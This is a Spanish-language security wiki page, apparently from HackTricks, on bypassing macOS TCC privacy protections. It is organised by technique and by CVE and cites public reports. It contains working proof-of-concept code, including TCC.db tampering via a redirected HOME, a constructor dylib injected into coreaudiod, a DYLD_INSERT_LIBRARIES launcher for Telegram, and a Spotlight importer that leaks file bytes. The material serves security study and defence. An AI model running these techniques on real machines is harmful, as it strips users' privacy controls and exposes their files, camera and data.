# <span class="translation-source-anchor" id="macos-tcc-bypasses"></span>Elusión de TCC en macOS

{{#include ../../../../../banners/hacktricks-training.md}}

Para obtener información sobre el almacenamiento de concesiones de TCC y la atribución del remitente y el destinatario de Automation, consulta [Descripción general de TCC en macOS](../index.html#identify-apple-events-sender-and-target-grants).

## <span class="translation-source-anchor" id="by-functionality"></span>Por funcionalidad

### <span class="translation-source-anchor" id="write-bypass"></span>Elusión de escritura

Esto no es una elusión, simplemente es así como funciona TCC: **No protege contra la escritura**. Si Terminal **no tiene acceso para leer el Escritorio de un usuario, aun así puede escribir en él**:

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

El **atributo extendido `com.apple.macl`** se añade al nuevo **archivo** para dar acceso de lectura a la **app que lo creó** .<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="tcc-clickjacking"></span>Clickjacking de TCC

Es posible **colocar una ventana sobre el aviso de TCC** para que el usuario lo **acepte** sin darse cuenta. Puedes encontrar una prueba de concepto en [TCC-ClickJacking](https://github.com/breakpointHQ/TCC-ClickJacking).<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>Solicitudes de TCC con nombres arbitrarios

Un atacante puede **crear apps con cualquier nombre** (p. ej., Finder, Google Chrome...) en **`Info.plist`** y hacer que soliciten acceso a una ubicación protegida por TCC. El usuario pensará que la aplicación legítima es la que solicita este acceso.\
Además, es posible **quitar la app legítima del Dock y poner allí la falsa**, de modo que, cuando el usuario haga clic en la falsa (que puede usar el mismo icono), esta podría llamar a la legítima, solicitar permisos de TCC y ejecutar malware, haciendo creer al usuario que la app legítima solicitó el acceso.<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

Más información y prueba de concepto en:


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>Elusión mediante SSH

De forma predeterminada, el acceso mediante **SSH solía tener «Acceso total al disco»**. Para desactivarlo, debe aparecer en la lista, pero estar deshabilitado (eliminarlo de la lista no revocará esos privilegios):<sup>[[2]](#references)</sup>

![Solicitud de TCC con un nombre arbitrario - Elusión mediante SSH: De forma predeterminada, el acceso mediante SSH solía tener «Acceso total al disco». Para desactivarlo, debe aparecer en la lista, pero estar deshabilitado (eliminarlo...](<../../../../../images/image (1077).png>)

Aquí puedes encontrar ejemplos de cómo algunos **programas maliciosos han logrado eludir esta protección**:

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> Ten en cuenta que ahora, para poder habilitar SSH, necesitas **Acceso total al disco**

### <span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>Gestión de extensiones - CVE-2022-26767

El atributo **`com.apple.macl`** se asigna a los archivos para dar a **cierta aplicación permiso para leerlos.** Este atributo se establece al **arrastrar\&soltar** un archivo sobre una app, o cuando el usuario **hace doble clic** en un archivo para abrirlo con la **aplicación predeterminada**.

Por lo tanto, un usuario podría **registrar una app maliciosa** para gestionar todas las extensiones y llamar a Launch Services para **abrir** cualquier archivo (de modo que la app maliciosa obtenga permiso para leerlo).<sup>[[23]](#references)</sup>

### iCloud

Con el derecho **`com.apple.private.icloud-account-access`** es posible comunicarse con el servicio XPC **`com.apple.iCloudHelper`** , que **proporcionará tokens de iCloud**.

**iMovie** y **Garageband** tenían este derecho y otros que lo permitían.

Para obtener más **información** sobre el exploit para **obtener tokens de iCloud** mediante ese derecho, consulta la charla: [**#OBTS v5.0: «¿Lo que pasa en tu Mac se queda en el iCloud de Apple?!» - Wojciech Regula**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>Filtración de datos de Spotlight importer mediante nombres de notificación Darwin

Un Spotlight importer puede leer el archivo que Spotlight pasa a su callback `GetMetadataForFile`, incluso cuando un proceso normal sin acceso total al disco no puede leerlo. A diferencia de la [inyección de código en un proceso autorizado por TCC](../macos-tcc-credential-and-data-theft.md), esto requiere una presencia local que permita instalar un importer y que se produzca un evento de indexación de Spotlight correspondiente. El importer está aislado en un entorno sandbox, pero las notificaciones Darwin que solo contienen el nombre pueden transmitir bytes a un destinatario fuera de ese entorno. Este es un canal de filtración de datos, no una vía para obtener acceso root ni acceso arbitrario a archivos desde el importer.<sup>[[24]](#references)</sup>

Declara el tipo de archivo de destino en `CFBundleDocumentTypes` → `LSItemContentTypes` del archivo `Info.plist` del importer y, luego, instala el paquete en `~/Library/Spotlight/` o en `Contents/Library/Spotlight/` de una app. Comprueba el registro con `mdimport -L`. La [sección sobre Spotlight importer](../../../../macos-auto-start-locations.md#spotlight-plugins) explica dónde colocar el paquete y cómo se asignan los tipos de archivo. El importer solo recibe los archivos para los que Spotlight lo selecciona; por lo general, un importer existente tiene prioridad. En macOS 26 Tahoe, según las pruebas comunicadas, `mdimport -i` no forzó de manera fiable la indexación recursiva inmediata, mientras que `mdimport -r ~/Library/Spotlight/Spotlight.mdimporter` solicitó volver a importar los UTI que reclama ese importer.<sup>[[24]](#references)</sup>

Para probar el canal, inicia un listener fuera del entorno sandbox con `notifyutil -w TEST_TEST_TEST` y, después, publica una notificación con `CFNotificationCenterGetDarwinNotifyCenter()`, el objeto `NULL` y `userInfo`. A diferencia de una notificación distribuida con una carga útil `userInfo`, la notificación Darwin solo tiene un nombre. Para los datos binarios, registra el listener externo para los nombres decimales `0` a `255` mediante `notify_register_dispatch`; asigna a cada registro del callback su valor en bytes. Dentro de `GetMetadataForFile`, lee solo el `pathToFile` proporcionado por Spotlight y envía cada byte como un nombre de notificación decimal:<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

El listener reconstruye la secuencia de bytes en lugar de leer directamente el archivo protegido por TCC. La PoC publicada recuperó los primeros 64 bytes de `knowledgeC.db` desde una terminal sin FDA y con SIP habilitado en macOS 26. Este método tiene poco ancho de banda y no es fiable para copiar grandes cantidades de datos: es posible que Spotlight no indexe ni vuelva a indexar el archivo de destino, y que varias instancias del importer intercalen los flujos de notificaciones. Consulta [Depuración y elusión del sandbox de macOS](../../macos-sandbox/macos-sandbox-debug-and-bypass/) para conocer otros mecanismos que atraviesan los límites del sandbox.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / Automatización

Una app con el permiso **`kTCCServiceAppleEvents`** podrá **controlar otras apps**. Esto significa que podría **abusar de los permisos concedidos a las otras apps**.<sup>[[2]](#references)</sup>

Para obtener más información sobre Apple Scripts, consulta:


{{#ref}}
macos-apple-scripts.md
{{#endref}}

Por ejemplo, si una app tiene **permiso de Automatización sobre `iTerm`**, como en este caso, **`Terminal`** tiene acceso a iTerm:

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>A través de iTerm

Terminal, que no tiene acceso a la FDA, puede llamar a iTerm, que sí lo tiene, y usarlo para realizar acciones:

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>A través del Finder

O, si una app tiene acceso a través del Finder, podría ejecutar un script como este:

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="by-app-behaviour"></span>Por el comportamiento de la app

### CVE-2020–9934 - TCC <a href="#c19b" id="c19b"></a>

El **daemon tccd** en espacio de usuario usaba la variable de entorno **env** **`HOME`** para acceder a la base de datos de usuarios de TCC desde: **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

Según [esta publicación de Stack Exchange](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686) y dado que el daemon TCC se ejecuta mediante `launchd` dentro del dominio del usuario actual, es posible **controlar todas las variables de entorno** que se le pasan.<sup>[[19]](#references)</sup>\
Así, un **atacante podría establecer la variable de entorno `$HOME`** en **`launchctl`** para que apunte a un **directorio** **controlado**, **reiniciar** el daemon **TCC** , y luego **modificar directamente la base de datos de TCC** para concederse **todos los permisos de TCC disponibles** sin pedir permiso al usuario final.<sup>[[1]](#references)</sup>\
PoC:

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### <span class="translation-source-anchor" id="cve-2021-30761---notes"></span>CVE-2021-30761 - Notas

Notas tenía acceso a ubicaciones protegidas por TCC, pero las notas recién creadas se **guardaban en una ubicación no protegida**. Por lo tanto, un atacante podía pedirle a Notas que copiara un archivo protegido en una nota y luego acceder a los datos resultantes desde la ubicación no protegida:

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="cve-2021-30782---translocation"></span>CVE-2021-30782 - Translocación

El binario `/usr/libexec/lsd`, junto con la biblioteca `libsecurity_translocate`, tenía el derecho `com.apple.private.nullfs_allow`, que le permitía crear un montaje **nullfs** , y el derecho `com.apple.private.tcc.allow` con **`kTCCServiceSystemPolicyAllFiles`** para acceder a todos los archivos.

Era posible añadir el atributo de cuarentena a «Library», llamar al servicio XPC **`com.apple.security.translocation`** y, entonces, este asignaba Library a **`$TMPDIR/AppTranslocation/d/d/Library`** , donde se podía **acceder** a todos los documentos de Library.

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 - Carrera de symlink en FileProvider

Las apps que delegan operaciones con archivos a un **ayudante con privilegios** (en este caso, **`fileproviderd`** / `Files.app`) copian o mueven elementos **en nombre del usuario**, por lo que la copia se ejecuta con los privilegios del ayudante y no con los de quien la solicita.

Jamf Threat Labs demostró que la validación de symlinks realizada antes de la operación puede ser objeto de una **condición de carrera**: en lugar de colocar el symlink en el **último** componente de la ruta (que se comprueba), el atacante sustituye un directorio **intermedio** de la ruta **después de que la copia ya haya comenzado**. El ayudante con privilegios sigue entonces el enlace controlado por el atacante y lee o escribe en ubicaciones protegidas por TCC **sin mostrar nunca un aviso**.<sup>[[5]](#references)</sup>

Los directorios que **no** están protegidos por un UUID aleatorio en su ruta (por ejemplo, `~/Library/Mobile Documents/com~apple~CloudDocs`) son los objetivos más fáciles, porque el atacante puede predecir la ruta completa para provocar la condición de carrera.

> [!TIP]
> Este es el patrón genérico que hay que buscar: **cualquier proceso con privilegios que resuelva una ruta más de una vez** (comprobar antes de usar, o que `rename()`/`copyfile()` resuelvan el origen y el destino por separado) puede ser objeto de una condición de carrera si se sustituye un directorio en mitad de la ruta. Solo `O_NOFOLLOW_ANY`, `openat()` en un descriptor de archivo de directorio ya abierto o `realpath()` + revalidación cierran realmente la ventana.

Más información en [**el informe de Jamf Threat Labs**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/).<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

`libsqlite3` se puede compilar con `SQLITE_ENABLE_SQLLOG`, que añade un hook de registro controlado por variables de entorno ([`test_sqllog.c` del proyecto upstream](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)):<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** : para **cada base de datos que se abre**, se escriben en `path` una **copia del archivo de la base de datos** y un registro de las instrucciones SQL (el directorio debe existir previamente).
- **`SQLITE_SQLLOG_REUSE_FILES=0`** : se crea **una copia nueva cada vez** que se abre o adjunta una base de datos, en lugar de reutilizar una.
- **`SQLITE_SQLLOG_CONDITIONAL`** : solo registra una conexión si existe un archivo `<database>-sqllog` junto a la base de datos principal.

Si puedes inyectar esta variable en un proceso que tenga **FDA** y abra bases de datos SQLite, este **copiará sin problema esas bases de datos protegidas** a un directorio que controles. Como el nombre del archivo de destino se deriva de datos controlados por un atacante, un **enlace simbólico colocado en el destino** convierte la misma primitiva en una **escritura arbitraria de archivos** con los privilegios del proceso objetivo.

### **SQLITE_AUTO_TRACE**

Si se establece la variable de entorno **`SQLITE_AUTO_TRACE`** , la biblioteca **`libsqlite3.dylib`** empezará a **registrar** todas las consultas SQL. Muchas aplicaciones usaban esta biblioteca, por lo que era posible registrar todas sus consultas SQLite.<sup>[[22]](#references)</sup>

Varias aplicaciones de Apple usaban esta biblioteca para acceder a información protegida por TCC.

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>Búsqueda de escrituras de archivos controladas por variables de entorno

Las dos entradas anteriores son ejemplos de la misma técnica genérica y merece la pena buscar más: **los frameworks cargados en aplicaciones con privilegios de TCC suelen exponer variables de entorno de depuración o registro que hacen que el proceso cree un archivo en una ruta controlada por quien lo invoca**.

Pasos para encontrarlas:

1. Elige un objetivo con FDA u otro permiso TCC valioso (`Music`, `TV`, `Terminal`, agentes MDM...) y enumera los frameworks que enlaza (`otool -L`, `vmmap`).
2. Busca cadenas `getenv` en esos frameworks: `strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`.
3. Establece las variables candidatas con `launchctl setenv NAME /path/you/control`, inicia la aplicación y observa qué hace en el sistema de archivos con `fs_usage -w -f filesys <pid>` o `sudo fs_usage | grep <path>`.
4. Si el proceso **crea o cambia de nombre** un archivo en tu directorio, tienes una primitiva de escritura: apunta el destino a un enlace simbólico (o compite por un directorio intermedio, como en el CVE-2024-44131 anterior) para redirigirlo a `~/Library/Application Support/com.apple.TCC/TCC.db`.

> [!TIP]
> Hay dos cosas que lo limitan. Primero, las variables **`DYLD_*` se ignoran en los binarios con runtime reforzado** , a menos que la aplicación incluya el derecho [`com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables) («un valor booleano que indica si la aplicación puede verse afectada por variables de entorno del enlazador dinámico, que pueden usarse para inyectar código en el proceso de la aplicación») — consulta también [Notarización: el runtime reforzado](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/). En segundo lugar, Apple elimina las variables de depuración de frameworks individuales cuando se notifican, por lo que una variable que funcionaba en una versión de macOS suele desaparecer en la siguiente. Si una aplicación se niega a iniciarse sin mostrar ningún mensaje después de que establezcas una, considera que esa variable ya ha sido filtrada.<sup>[[7]](#references)[[8]](#references)</sup>

Consulta [Secuestro de Dyld en macOS y DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md) para ver el truco equivalente con variables del enlazador.

### <span class="translation-source-anchor" id="apple-remote-desktop"></span>Escritorio remoto de Apple

Como root, podrías activar este servicio y el **agente de ARD tendría acceso completo al disco** , que luego un usuario podría aprovechar para hacer que copie una nueva **base de datos de usuarios de TCC**.

## <span class="translation-source-anchor" id="by-nfshomedirectory"></span>Mediante **NFSHomeDirectory**

TCC usa una base de datos en la carpeta HOME del usuario para controlar el acceso a los recursos específicos de ese usuario en **$HOME/Library/Application Support/com.apple.TCC/TCC.db**.\
Por lo tanto, si el usuario consigue reiniciar TCC con una variable de entorno $HOME que apunte a una **carpeta diferente**, podría crear una nueva base de datos de TCC en **/Library/Application Support/com.apple.TCC/TCC.db** y engañar a TCC para que conceda cualquier permiso de TCC a cualquier app.

> [!TIP]
> Ten en cuenta que Apple usa el ajuste almacenado en el perfil del usuario, en el atributo **`NFSHomeDirectory`** , para el **valor de `$HOME`**; por lo tanto, si comprometes una aplicación con permisos para modificar este valor (**`kTCCServiceSystemPolicySysAdminFiles`**), puedes **convertir en arma** esta opción mediante una elusión de TCC.

### [CVE-2020–9934 - TCC](#c19b) <a href="#c19b" id="c19b"></a>

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility"></span>[CVE-2020-27937 - Utilidad de Directorios](#cve-2020-27937-directory-utility-1)

### CVE-2021-30970 - Powerdir

El **primer POC** usa [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/) y [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/) para modificar la carpeta **HOME** del usuario.

1. Obtén un blob _csreq_ para la app objetivo.
2. Coloca un archivo _TCC.db_ falso con los permisos necesarios y el blob _csreq_ .
3. Exporta la entrada del usuario en Directory Services con [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/).
4. Modifica la entrada de Directory Services para cambiar el directorio de inicio del usuario.
5. Importa la entrada modificada de Directory Services con [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/).
6. Detén el _tccd_ del usuario y reinicia el proceso.

El segundo POC usaba **`/usr/libexec/configd`** , que tenía `com.apple.private.tcc.allow` con el valor `kTCCServiceSystemPolicySysAdminFiles`.\
Era posible ejecutar **`configd`** con la opción **`-t`** ; un atacante podía especificar un **paquete personalizado para cargar**. Por lo tanto, el exploit **sustituye** el método **`dsexport`** y **`dsimport`** para cambiar el directorio de inicio del usuario por una **inyección de código en `configd`**.

Para más información, consulta el [**informe original**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/).<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="by-process-injection"></span>Mediante inyección de procesos

Existen diferentes técnicas para inyectar código en un proceso y abusar de sus privilegios de TCC:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

Además, la técnica de inyección de procesos más común para eludir TCC es mediante **complementos (cargar una biblioteca)**.\
Los complementos son código adicional, normalmente en forma de bibliotecas o archivos plist, que **carga la aplicación principal** y se ejecuta en su contexto. Por lo tanto, si la aplicación principal tenía acceso a archivos restringidos por TCC (mediante permisos concedidos o derechos), el **código personalizado también lo tendrá**.

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility-1"></span>CVE-2020-27937 - Utilidad de Directorio

La aplicación `/System/Library/CoreServices/Applications/Directory Utility.app` tenía el derecho **`kTCCServiceSystemPolicySysAdminFiles`**, cargaba complementos con la extensión **`.daplug`** y **no tenía habilitado el tiempo de ejecución reforzado** .

Para aprovechar esta CVE, se **cambia** **`NFSHomeDirectory`** (abusando del derecho anterior) para **tomar el control de la base de datos TCC del usuario** y eludir TCC.

Para obtener más información, consulta el [**informe original**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/).<sup>[[12]](#references)</sup>

### CVE-2020-29621 - Coreaudiod

El binario **`/usr/sbin/coreaudiod`** tenía los derechos `com.apple.security.cs.disable-library-validation` y `com.apple.private.tcc.manager`. El primero **permitía la inyección de código** y el segundo le daba acceso para **gestionar TCC**.

Este binario permitía cargar **complementos de terceros** desde la carpeta `/Library/Audio/Plug-Ins/HAL`. Por lo tanto, era posible **cargar un complemento y abusar de los permisos de TCC** con esta prueba de concepto:<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

Para obtener más información, consulta el [**informe original**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/).<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>Complementos de la capa de abstracción de dispositivos (DAL)

Las aplicaciones del sistema que abren el flujo de la cámara mediante Core Media I/O (aplicaciones con **`kTCCServiceCamera`**) cargan **estos complementos en el proceso** , ubicados en `/Library/CoreMediaIO/Plug-Ins/DAL` (sin restricciones de SIP).

Basta con guardar allí una biblioteca con el **constructor** habitual para **inyectar código**.

Varias aplicaciones de Apple eran vulnerables a esto.

### Firefox

La aplicación Firefox tenía los derechos `com.apple.security.cs.disable-library-validation` y `com.apple.security.cs.allow-dyld-environment-variables`:<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

Para obtener más información sobre cómo aprovechar fácilmente esta vulnerabilidad, [**consulta el informe original**](https://wojciechregula.blog/post/how-to-rob-a-firefox/).<sup>[[14]](#references)</sup>

### CVE-2020-10006

El binario `/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl` tenía los derechos **`com.apple.private.tcc.allow`** y **`com.apple.security.get-task-allow`**, que permitían inyectar código en el proceso y usar los privilegios de TCC.

### CVE-2023-26818 - Telegram

Telegram tenía los derechos **`com.apple.security.cs.allow-dyld-environment-variables`** y **`com.apple.security.cs.disable-library-validation`**, por lo que era posible aprovecharlo para **acceder a sus permisos** , como grabar con la cámara. Puedes [**encontrar la carga útil en el informe**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/).<sup>[[15]](#references)</sup>

Observa cómo, para usar la variable de entorno para cargar una biblioteca, se creó un **plist personalizado** para inyectar esta biblioteca y se usó **`launchctl`** para iniciarla:<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

## <span class="translation-source-anchor" id="by-open-invocations"></span>Mediante invocaciones de open

Es posible invocar **`open`** incluso estando en un entorno aislado

### <span class="translation-source-anchor" id="terminal-scripts"></span>Scripts de Terminal

Es bastante común conceder **Acceso total al disco (FDA)** a Terminal, al menos en equipos utilizados por personas del sector tecnológico. Y es posible invocar scripts **`.terminal`** con él.

Los scripts **`.terminal`** son archivos plist como este, con el comando que se ejecutará en la clave **`CommandString`** :

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

Una aplicación podría escribir un script de Terminal en una ubicación como /tmp e iniciarlo con un comando como:

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="by-mounting"></span>Mediante el montaje

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771: elusión de TCC y escalada de privilegios mediante mount_apfs

**Cualquier usuario** (incluso los que no tienen privilegios) puede crear y montar una instantánea de Time Machine y **acceder a TODOS los archivos** de esa instantánea.\
El **único privilegio** necesario es que la aplicación utilizada (como `Terminal`) tenga acceso de **Acceso total al disco** (FDA) (`kTCCServiceSystemPolicyAllfiles`), que debe conceder un administrador.<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

Puede encontrarse una explicación más detallada [**en el informe original**](https://theevilbit.github.io/posts/cve_2020_9771/).<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 y CVE-2021-30808: montaje sobre el archivo TCC

Aunque el archivo de la base de datos TCC está protegido, era posible **montar un archivo TCC.db nuevo sobre el directorio** :

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
    os.system("hdiutil create /tmp/tmp.dmg -size 2m -ov -volname \"tccbypass\" -fs APFS 1>/dev/null")
    os.system("mkdir /tmp/mnt")
    os.system("hdiutil attach -owners off -mountpoint /tmp/mnt /tmp/tmp.dmg 1>/dev/null")
    os.system("mkdir -p /tmp/mnt/Application\ Support/com.apple.TCC/")
    os.system("cp /tmp/TCC.db /tmp/mnt/Application\ Support/com.apple.TCC/TCC.db")
    os.system("hdiutil detach /tmp/mnt 1>/dev/null")
```

Consulta el **exploit completo** en el [**informe original**](https://theevilbit.github.io/posts/cve-2021-30808/).<sup>[[21]](#references)</sup>

### CVE-2024-40855

Como se explica en el [informe original](https://www.kandji.io/blog/macos-audit-story-part2), esta CVE aprovechaba `diskarbitrationd`.<sup>[[16]](#references)</sup>

La función `DADiskMountWithArgumentsCommon` del framework público `DiskArbitration` realizaba las comprobaciones de seguridad. Sin embargo, era posible eludirlas llamando directamente a `diskarbitrationd` y, por tanto, usar elementos `../` en la ruta y enlaces simbólicos.

Esto permitía a un atacante realizar montajes arbitrarios en cualquier ubicación, incluso sobre la base de datos TCC, gracias al derecho `com.apple.private.security.storage-exempt.heritable` de `diskarbitrationd`.

### ASR

